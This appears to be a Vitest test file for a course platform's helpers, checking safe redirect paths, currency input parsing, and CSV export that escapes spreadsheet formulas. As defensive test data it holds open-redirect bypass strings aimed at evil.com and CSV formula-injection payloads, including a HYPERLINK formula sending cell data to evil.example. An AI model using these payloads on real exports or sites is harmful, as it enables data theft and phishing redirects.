import { describe, expect, it } from 'vitest'
import { safeRedirectPath } from '#/lib/hosts'
import { toCsv, csvCell } from '#/lib/csv'
import { parseMoneyInput } from '#/lib/money'

describe('hosts + ids', () => {
  it('only allows local redirects', () => {
    expect(safeRedirectPath('/library')).toBe('/library')
    expect(safeRedirectPath('/learn/a/b?x=1#y')).toBe('/learn/a/b?x=1#y')
    expect(safeRedirectPath('//evil.com')).toBe('/')
    expect(safeRedirectPath('https://evil.com')).toBe('/')
    expect(safeRedirectPath('/\\evil.com')).toBe('/')
    expect(safeRedirectPath('/.//evil.com')).toBe('/')
    expect(safeRedirectPath('/\tfoo')).toBe('/')
    expect(safeRedirectPath('/foo\\bar')).toBe('/')
    expect(safeRedirectPath('not-a-path')).toBe('/')
  })
})

describe('money edge cases', () => {
  it('takes whole amounts only for zero-decimal currencies', () => {
    expect(parseMoneyInput('1200', 'jpy')).toBe(1200)
    expect(parseMoneyInput('¥1,200', 'jpy')).toBe(1200)
    expect(parseMoneyInput('1200.5', 'jpy')).toBeNull()
    expect(parseMoneyInput('1200.', 'jpy')).toBeNull()
    expect(parseMoneyInput('12.5', 'gbp')).toBe(1250)
    expect(parseMoneyInput('12.555', 'gbp')).toBeNull()
  })
})

describe('CSV export', () => {
  it('neutralises cells a spreadsheet would run as a formula', () => {
    expect(csvCell('=HYPERLINK("https://x/?"&B2,"click")')).toBe(`"'=HYPERLINK(""https://x/?""&B2,""click"")"`)
    expect(csvCell('+1 555')).toBe("'+1 555")
    expect(csvCell('-2+3')).toBe("'-2+3")
    expect(csvCell('@SUM(A1)')).toBe("'@SUM(A1)")
    expect(csvCell('\t=1')).toBe("'\t=1")
    expect(csvCell('\r=1')).toBe(`"'\r=1"`)
    expect(csvCell('Priya Nair')).toBe('Priya Nair')
    expect(csvCell('a, b')).toBe('"a, b"')
    expect(csvCell(42)).toBe('42')
    expect(csvCell(null)).toBe('')
    expect(
      toCsv([
        ['Name', 'Progress %'],
        ['=cmd', 7],
      ]),
    ).toBe("Name,Progress %\r\n'=cmd,7")
  })
})

describe('Students CSV export', () => {
  it('writes a hostile student name as text', async () => {
    const { studentsCsv } = await import('#/components/payments/student-access')
    const csv = studentsCsv([
      {
        id: 'u1',
        name: '=HYPERLINK("https://evil.example/?"&B2,"click")',
        email: '@evil@example.com',
        access: 'free',
        boughtCount: 0,
        coursesLabel: 'Pixel art from zero',
        progressPct: 10,
        lastActive: null,
        hasAllAccess: false,
        hasBought: false,
        freeOnly: true,
        graceEndsAt: null,
      },
    ])
    const [, row] = csv.split('\r\n')
    expect(row).toBe(
      `"'=HYPERLINK(""https://evil.example/?""&B2,""click"")",'@evil@example.com,Free,Pixel art from zero,10,`,
    )
  })
})
